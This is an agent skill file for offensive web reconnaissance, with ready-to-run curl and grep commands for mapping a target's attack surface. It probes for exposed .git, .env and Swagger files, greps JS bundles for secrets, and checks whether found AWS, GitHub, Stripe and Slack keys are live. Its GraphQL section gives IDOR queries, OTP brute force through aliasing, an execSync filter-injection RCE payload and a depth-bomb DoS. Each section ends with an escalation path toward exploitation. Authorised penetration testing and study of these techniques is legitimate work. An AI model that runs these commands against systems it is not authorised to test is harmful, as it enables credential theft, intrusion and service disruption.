---
name: recon-discovery
author: Bulletdev
description: Reconnaissance and information discovery techniques - CSP analysis, Swagger/OpenAPI, secrets in JS/config, error disclosure, framework config exposure, GraphQL introspection - from AnarCry knowledge base.
---

# Recon & Information Discovery

Use this skill when beginning reconnaissance against a target, when you encounter API endpoints, JavaScript bundles, error pages, or GraphQL interfaces, or when you need to map the attack surface passively before active testing.

This skill consolidates proven discovery techniques from the AnarCry scanner knowledge base. Each section provides detection methods, extraction commands, and escalation paths. For full details including CVEs and false positive indicators, see the referenced files in `references/`.

---

## 1. CSP-Based API Surface Discovery

**When:** Any target that returns Content-Security-Policy headers.

CSP headers document the application's API surface by listing allowed domains in `connect-src`, `script-src`, and other directives. This is passive recon that generates zero WAF alerts.

**Extraction:**

```bash
# Extract CSP from headers
curl -sI 'https://TARGET/' | grep -i content-security-policy

# Parse connect-src (backend APIs)
curl -sI 'https://TARGET/' | grep -i content-security-policy | tr ';' '\n' | grep connect-src

# Also check report-only (usually more verbose)
curl -sI 'https://TARGET/' | grep -i content-security-policy-report-only

# Check meta tag fallback
curl -s 'https://TARGET/' | grep -i 'content-security-policy'
```

**What to look for:**

- Internal APIs: domains containing `internal`, `staging`, `admin`, `dev`, `api-internal`
- Backend endpoints in `connect-src` - these are the actual API servers
- Third-party services that may be accessible without auth
- Cloud platform slugs revealing infrastructure

**Escalation:** Probe discovered internal APIs for unauthenticated access. Register discovered domains for downstream modules (SSRF targets, subdomain takeover candidates).

> Reference: `references/csp_api_discovery.md`

---

## 2. Swagger/OpenAPI Specification Exposure

**When:** Testing any API-backed application, especially Spring Boot, FastAPI, Express, or .NET targets.

An exposed API spec is a complete map of every endpoint, parameter, schema, and auth requirement - no fuzzing needed.

**Discovery paths (test all):**

```text
/swagger.json               /openapi.json
/v2/api-docs                /v3/api-docs
/swagger-ui.html            /swagger-ui/index.html
/api-docs                   /swagger-resources
/api/swagger.json           /api/v1/swagger.json
/api/openapi.json           /docs/api-docs
/swagger.yaml               /openapi.yaml
/v3/api-docs.yaml           /redoc
```

**Bypass techniques:**

```bash
# Direct access
curl -s https://TARGET/swagger.json | python3 -m json.tool

# Path traversal variant
curl -s https://TARGET/api/../swagger.json

# Version prefix enumeration
curl -s https://TARGET/api/v1/swagger.json
curl -s https://TARGET/api/v2/swagger.json
```

**What to extract from spec:**

- Admin/internal/debug endpoints not linked in the UI
- Endpoints accepting DELETE/PUT without documented auth
- Data models revealing internal schemas (user roles, permissions, PII fields)
- Server URLs revealing staging/internal environments

**Escalation:** Use discovered endpoints to target IDOR, injection, mass assignment. Admin endpoints may lack auth checks.

> Reference: `references/swagger_discovery.md`

---

## 3. Sensitive Endpoint and File Exposure

**When:** Starting active recon on any web target.

Probe for files and endpoints that should never be publicly accessible: source control, environment files, backups, debug panels.

**Critical paths to test:**

```text
# Source control
/.git/config    /.git/HEAD    /.git/logs/HEAD    /.svn/entries

# Environment and config
/.env    /.env.local    /.env.production    /.env.backup
/config.json    /config.yaml    /settings.json

# Backups and dumps
/backup.sql    /database.sql    /dump.sql    /backup.tar.gz    /backup.zip

# Debug and admin
/phpinfo.php    /info.php    /console    /debug    /trace
/actuator    /actuator/env    /actuator/heapdump
/admin    /admin/login    /wp-admin    /phpmyadmin

# Infrastructure
/server-status    /nginx_status    /pprof    /jenkins/script
/.DS_Store    /robots.txt    /sitemap.xml
```

**Git repository reconstruction:**

```bash
# Check if .git is exposed
curl -s -o /dev/null -w "%{http_code}" https://TARGET/.git/config

# Full dump
git-dumper https://TARGET/.git/ output-dir/

# Search history for secrets (even deleted ones persist in reflog)
trufflehog filesystem output-dir/
gitleaks detect --source output-dir/
```

**Path variation techniques:**

- With/without trailing slash
- Case variations: `/Admin`, `/ADMIN`, `/aDmin`
- Extension variants: `.bak`, `.old`, `.swp`, `.orig`, `~`
- Prefix variants: `/old-`, `/bkp-`, `/copy-`

**Escalation:** .git dump + trufflehog for credentials in commit history. .env files for database/API credentials. Actuator endpoints for env vars and heap dumps. Admin panels for direct access.

> Reference: `references/sensitive_endpoint_exposure.md`

---

## 4. Secrets Exposure in Client-Side Code

**When:** Target serves JavaScript bundles (SPA, React, Next.js, Vue, Angular) or you find source maps.

Secrets hardcoded in JS bundles, source maps, HTML, or config endpoints are directly exploitable.

**Secret patterns to grep:**

```bash
# AWS Access Key
grep -oP 'AKIA[0-9A-Z]{16}' bundle.js

# GitHub Token
grep -oP 'ghp_[A-Za-z0-9_]{36,}' bundle.js

# Stripe Secret Key
grep -oP 'sk_live_[0-9a-zA-Z]{24,}' bundle.js

# Slack Bot Token
grep -oP 'xoxb-[0-9]{10,13}-[0-9]{10,13}-[a-zA-Z0-9]{24,}' bundle.js

# Google/Firebase API Key
grep -oP 'AIza[0-9A-Za-z\-_]{35}' bundle.js

# SendGrid
grep -oP 'SG\.[A-Za-z0-9\-_]{22}' bundle.js

# Generic patterns
grep -iE '(secret|password|api_key|token|private_key)\s*[:=]\s*["'"'"'][^"'"'"']+' bundle.js
```

**Source map discovery:**

```bash
# Find source map references
curl -s https://TARGET/static/js/main.js | grep -oP 'sourceMappingURL=\K[^\s]+'

# Download and search (original source with all pre-minification secrets)
curl -s https://TARGET/static/js/main.js.map | grep -oP 'api[_-]?key["\s:=]+[A-Za-z0-9\-_]{16,}'
```

**JS chunk discovery (Next.js, Webpack):**

```bash
curl -s https://TARGET | grep -oP '/_next/static/chunks/[a-zA-Z0-9._-]+\.js'
curl -s https://TARGET | grep -oP '/static/js/[a-zA-Z0-9._-]+\.js'
```

**Validation commands (confirm keys are live):**

```bash
# AWS
aws sts get-caller-identity --access-key-id AKIA... --secret-access-key ...

# GitHub
curl -sH "Authorization: token ghp_..." https://api.github.com/user

# Stripe
curl -s https://api.stripe.com/v1/charges -u sk_live_...:

# Slack
curl -s "https://slack.com/api/auth.test?token=xoxb-..."
```

**False positives:** Example keys (`AKIAIOSFODNN7EXAMPLE`), test keys (`sk_test_`), hashes mistaken for tokens, public keys intended for client-side (Stripe `pk_live_`, Firebase API Key with domain restrictions).

**Escalation:** AWS keys for S3/EC2 access. GitHub tokens for private repos and CI/CD secrets. Stripe keys for financial operations. JWT secrets for token forgery.

> Reference: `references/secrets_exposure.md`

---

## 5. Error Disclosure and Information Leakage

**When:** Any endpoint returns detailed error messages, stack traces, or version information.

Error pages in production expose stack traces, file paths, framework versions, database info, and sometimes credentials.

**Trigger techniques:**

```bash
# Malformed JSON
curl -s -D - https://TARGET/api -X POST \
  -H 'Content-Type: application/json' -d '{"broken": }'

# Unexpected Content-Type
curl -s -D - https://TARGET/ -X POST \
  -H 'Content-Type: application/xml' -d '<x>'

# Type confusion
curl -s -D - https://TARGET/api/user/undefined
curl -s -D - https://TARGET/api/user/null
curl -s -D - https://TARGET/api/user/NaN

# SQL-like input
curl -s -D - "https://TARGET/?id='"

# Deep nonexistent path
curl -s -D - https://TARGET/api/v1/nonexistent/path/that/does/not/exist

# Oversized parameter
curl -s -D - "https://TARGET/?x=$(python3 -c 'print("A"*2000)')"
```

**What to extract:**

- Stack traces: class names, method names, line numbers, dependency versions
- File system paths: `/home/deploy/app/src/...` reveals OS, deploy user, app structure
- Server/framework versions: `Server: Apache/2.4.49`, `X-Powered-By: Express/4.17.1`
- Database info: DBMS type, table names, connection strings
- Environment variables: `DATABASE_URL`, `AWS_SECRET_ACCESS_KEY`, `JWT_SECRET`

**Escalation chains:**

- Error disclosure + LFI: revealed paths make path traversal precise instead of brute-force
- Error disclosure + SQLi: DB error messages convert blind SQLi to error-based with direct exfiltration
- Error disclosure + RCE: exact framework versions enable targeted exploit selection
- Error disclosure + SSRF: internal hostnames revealed in errors (`db.internal:5432`) become SSRF targets

> Reference: `references/error_disclosure.md`

---

## 6. Framework Configuration Exposure

**When:** Target uses Nuxt.js, Next.js, Remix, Vite, or any SPA framework that injects runtime config.

Modern frameworks embed configuration in global JavaScript variables that are readable by anyone.

**Extraction:**

```bash
# Next.js __NEXT_DATA__
curl -s https://TARGET | grep -oP '(?<=<script id="__NEXT_DATA__" type="application/json">)[^<]+'

# Nuxt.js __NUXT__
curl -s https://TARGET | grep -oP 'window\.__NUXT__\s*=\s*\K\{[^;]+'

# Generic config patterns
curl -s https://TARGET | grep -iE '(secret|password|api_key|apikey|token|private_key)\s*[:=]\s*["'"'"'][^"'"'"']+'

# All URLs in config blocks
curl -s https://TARGET | grep -oE 'https?://[^"'"'"' ]+'

# Internal URLs specifically
curl -s https://TARGET | grep -oE 'https?://[a-zA-Z0-9._-]+\.(internal|local|corp|private|staging|dev|test)[^"'"'"' ]*'

# Backend URL assignments in JS bundles
curl -s https://TARGET/_nuxt/entry.js | grep -oiE '(apiBase|baseURL|API_URL|BACKEND_URL|SERVER_URL)\s*[:=]\s*["'"'"'][^"'"'"']+'
```

**Browser console (when interactive):**

```javascript
JSON.stringify(window.__NEXT_DATA__?.runtimeConfig, null, 2)
JSON.stringify(window.__NUXT__?.config?.public, null, 2)
JSON.stringify(window.__remixContext, null, 2)
window.env || window._env_ || window.__ENV__ || window.APP_CONFIG
```

**Keys that should never be in public config:**

```text
API_KEY / SECRET_KEY / DATABASE_URL / MONGO_URI / REDIS_URL
AWS_ACCESS_KEY_ID / AWS_SECRET_ACCESS_KEY
STRIPE_SECRET_KEY / GITHUB_TOKEN / JWT_SECRET
SMTP_PASSWORD / SESSION_SECRET / SENTRY_DSN
```

**Escalation:** Backend URLs become SSRF targets. Dangling backend references become subdomain takeover candidates. Credentials found in config blocks provide direct service access. Feature flags reveal untested code paths.

> Reference: `references/framework_config_exposure.md`

---

## 7. GraphQL Introspection and Abuse

**When:** Target exposes a GraphQL endpoint (detected via path probing or response format).

GraphQL's single endpoint concentrates the entire attack surface. Introspection reveals everything; even without it, field suggestions leak schema incrementally.

**Endpoint discovery:**

```bash
# Test common paths
for path in /graphql /api/graphql /v1/graphql /gql /query /graphiql /playground; do
  code=$(curl -s -o /dev/null -w "%{http_code}" -X POST "https://TARGET$path" \
    -H 'Content-Type: application/json' -d '{"query":"{ __typename }"}')
  echo "$path -> $code"
done
```

**Introspection:**

```bash
# Full schema dump
curl -s https://TARGET/graphql -H 'Content-Type: application/json' \
  -d '{"query":"{ __schema { types { name kind fields { name type { name kind ofType { name kind } } } } } }"}'

# Introspection bypass (when disabled) - prepend __schema
curl -s https://TARGET/graphql -H 'Content-Type: application/json' \
  -d '{"query":"query __schema { __schema { types { name fields { name } } } }"}'

# Field suggestion probe (error leaks field names)
curl -s https://TARGET/graphql -H 'Content-Type: application/json' \
  -d '{"query":"{ user { nonexistent_xyz } }"}'
# Look for: "Did you mean 'name', 'email', 'passwordHash'?"

# Try via WebSocket (may bypass REST-level restrictions)
# ws://TARGET/graphql -> {"type":"start","payload":{"query":"{ __schema { types { name } } }"}}
```

**IDOR and authorization testing:**

```graphql
# Direct user access
{ user(id: "123") { id email role passwordHash } }

# Node interface (decode base64 IDs)
{ node(id: "VXNlcjoxMjM=") { ... on User { id email role } } }

# Cross-tenant mutation
mutation { updateUser(id: "OTHER_USER_ID", input: { role: "ADMIN" }) { id role } }
```

**Batching for brute force / rate limit bypass:**

```graphql
# Alias enumeration (single request, many operations)
{
  u1: user(id: "1") { email }
  u2: user(id: "2") { email }
  u3: user(id: "3") { email }
}

# OTP brute force via mutation aliasing
mutation {
  a0001: verifyPhone(input:{code:"000001"}) { success }
  a0002: verifyPhone(input:{code:"000002"}) { success }
}

# Negative cost bypass
{ cheapQuery(first: -100) { nodes { id } } }
```

**Advanced attacks:**

```graphql
# Filter injection ($where/sift - RCE vector)
{ tasks(filter: "{\"$where\": \"process.mainModule.require('child_process').execSync('id')\"}") { id } }

# Depth bomb (DoS)
{ user(id:"1") { friends { friends { friends { friends { friends { id } } } } } } }
```

**Escalation:** Introspection + IDOR for mass data extraction. Batching + brute force for credential stuffing. Mutation + mass assignment for privilege escalation. Filter injection for RCE. SSRF via URL-accepting fields (`avatarUrl`, `webhookUrl`).

> Reference: `references/graphql_misconfiguration.md`

---

## Methodology Summary

**Passive phase (zero alerts):**

1. Extract CSP headers - map backend APIs and third-party services
2. Check `__NEXT_DATA__`, `__NUXT__`, `window.env` - extract runtime config
3. Download and search JS bundles for hardcoded secrets
4. Check for source maps (`.map` files) - full original source

**Active phase (light probing):**
5. Probe sensitive paths: `.git`, `.env`, `swagger.json`, `actuator`, admin panels
6. Trigger error responses with malformed input - extract versions, paths, DB info
7. Test GraphQL endpoints - introspection, field suggestions, IDOR

**Validation phase:**
8. Validate discovered credentials against their respective APIs
9. Test discovered internal URLs for unauthenticated access
10. Reconstruct .git repositories and search commit history for secrets

Each discovery feeds downstream attack modules: secrets enable direct access, error disclosure enables precise exploitation, API specs map the full attack surface, and GraphQL schemas expose authorization gaps.
